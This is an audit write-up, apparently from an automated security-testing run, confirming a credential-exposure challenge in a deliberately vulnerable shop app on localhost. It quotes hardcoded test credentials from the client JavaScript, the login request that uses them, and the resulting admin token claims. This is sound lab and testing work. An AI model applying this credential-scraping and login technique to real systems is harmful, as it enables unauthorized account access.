# H12 audit — exposedCredentialsChallenge

**Hypothesis:** Test/default credentials are exposed in client assets or config and can log in a real account.  
**Auditor method:** Independent discovery from live client bundles + login against `POST /rest/user/login`.  
**Did not consult:** verifier evidence `H12.md`, target solution docs, or known-issue walkthroughs.

## Independent reproduction

### 1. Locate client bundles

`GET http://localhost:3000/` returns script tags for public JS, including `main.js` (HTTP 200, ~784 KB).

### 2. Search `main.js` for hardcoded credentials

Downloaded `http://localhost:3000/main.js` and scanned for email/password literals. Found (login form component, minified):

```
testingUsername="testing@juice-sh.op";testingPassword="IamUsedForTesting"
```

Surrounding context (excerpt from live `main.js`):

```
clientId="1005568560502-6hm16lef8oh46hr2d98vf2ohlnj4nfhq.apps.googleusercontent.com";
oauthUnavailable=!0;redirectUri="";
testingUsername="testing@juice-sh.op";testingPassword="IamUsedForTesting";
ngOnInit(){...}
```

These strings are shipped to every browser that loads the SPA — no auth required to fetch `main.js`.

### 3. Use exposed credentials against login API

```http
POST /rest/user/login
Content-Type: application/json

{"email":"testing@juice-sh.op","password":"IamUsedForTesting"}
```

**Result:** HTTP **200** with authentication payload:

```json
{
  "authentication": {
    "token": "<JWT>",
    "bid": 6,
    "umail": "testing@juice-sh.op"
  }
}
```

Decoded JWT payload (claims only; not used as a secret):

```json
{
  "data": {
    "id": 22,
    "email": "testing@juice-sh.op",
    "role": "admin",
    "isActive": true,
    "profileImage": "assets/public/images/uploads/defaultAdmin.png"
  },
  "bid": 6
}
```

Successful session for a real, active **admin** account.

## Verdict

**audited-confirmed.** Client-side `main.js` hardcodes test credentials `testing@juice-sh.op` / `IamUsedForTesting`. Those credentials authenticate via `POST /rest/user/login` and yield a valid admin JWT.

## Success criteria (auditor-defined)

| Criterion | Observed |
|-----------|----------|
| Credentials present in publicly fetchable client asset | Yes — `main.js` |
| Login with those credentials returns 200 + token | Yes |
| Token maps to a real account | Yes — email `testing@juice-sh.op`, role `admin` |
